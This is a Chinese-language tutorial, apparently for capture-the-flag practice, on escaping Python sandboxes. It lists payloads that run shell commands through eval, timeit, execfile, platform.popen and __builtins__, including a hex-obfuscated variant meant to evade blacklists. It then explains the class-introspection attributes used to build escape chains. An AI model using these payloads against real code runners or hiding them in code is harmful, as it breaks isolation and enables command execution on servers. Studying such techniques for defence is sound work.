---
title: python沙箱逃逸
date: 2026-11-30
---

# Python 沙箱逃逸

## 沙箱

沙箱就是一种将不可信代码隔离起来并运行的安全机制，目的是限制不可信代码运行时的访问权限。

例如一个线上的python运行器。用户上传代码，服务器帮用户跑。但因为用户上传的内容可能是危险代码，所以对服务器来说这个代码是不可信的，所以需要把这个代码放进沙箱，对这个沙箱里运行代码的访问权限做限制，包括能读写哪些文件、能不能联网、能用多少 CPU 和内存、能调用哪些系统调用。

## python沙箱逃逸

沙箱逃逸就是绕过沙箱的种种限制，最后获得与 os.system("cat /flag") 等价的能力

## python中的危险函数

### 函数：execfile() （python2）

作用：将一个文件的内容当作源码执行

```python
execfile('/usr/lib/python2.7/os.py')
system('cat /flag')	 # ← 注意：没有 os. 前缀
```

### 函数：timeit()

作用：拿一个代码跑N次，测试代码的耗时，用来比较"列表推导式和 for 循环哪个快"这种问题。

```python
timeit.timeit("__import__('os').system('dir')", number=1)
```

### 函数：eval(）

作用：拿一段字符串当表达式求值

```python
eval('__import__("os").system("dir")')
```

### 模块：platform

- 方法：popen()
- 作用：执行系统命令

```python
import platform
print platform.popen('dir').read()
```

## 沙箱限制绕过

正常的 Python 沙箱会以黑名单的形式禁止使用一些模块如 os 或以白名单的形式只允许用户使用沙箱提供的模块，用以阻止用户的危险操作。

当我们不能导入模块，或者想要导入的模块被禁，那么我们只能寻求 Python 本身内置函数（即通常不用人为导入，Python 本身默认已经导入的函数）。

### 模块：builtins

作用：builtins它是"内建命名空间"，是一个python自动引入的模块，不需要我们import，里面的函数就是我们常说的python的内置函数，内置函数也被成为 builtin 函数（例如print）。我们可以通过 dict 引入我们想要引入的模块。

### 类：dict

作用：列出一个模组 / 类 / 对象 下面 所有的属性和函数。

```python
__builtins__.__dict__['__import__']('os').system('whoami')
```

### 十六进制编码绕过

```python
__builtins__.__dict__['\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f']('\x6f\x73')['\x73\x79\x73\x74\x65\x6d']('whoami')
```

## 三、类的继承

### `__class__`

返回这个对象所属的类。

```python
class a: pass
class b(a): pass
class c(b): pass
class d(c): pass
obj = c()
print(obj.__class__)
```

输出：

```text
<class '__main__.c'>
```

### `__base__`

返回该类的**直接**父类，只有一个。

```python
print(obj.__class__.__base__)
```

输出：

```text
<class '__main__.b'>
```

再叠一层就是再往上一层父类：

```python
print(obj.__class__.__base__.__base__)
```

输出：

```text
<class '__main__.a'>
```

Python 里所有类最终都继承自 `object`，`object` 本身没有父类。

```python
print(obj.__class__.__base__.__base__.__base__)            # <class 'object'>
print(obj.__class__.__base__.__base__.__base__.__base__)    # None
```

### `__mro__`

返回一个元组，第一个元素是当前类自己，后面依次是全部祖先，按方法解析顺序排列。

```python
print(obj.__class__.__mro__)
```

输出：

```text
(<class '__main__.c'>, <class '__main__.b'>, <class '__main__.a'>, <class 'object'>)
```

因为是元组，可以用下标取指定的类：

```python
print(obj.__class__.__mro__[3])
```

输出：

```text
<class 'object'>
```

### `__subclasses__()`

返回该类的**直接**子类列表。

```python
print(obj.__class__.__mro__[3].__subclasses__())
```

输出：

```python
[<class 'type'>, <class 'async_generator'>, ...（后面省略）]
```
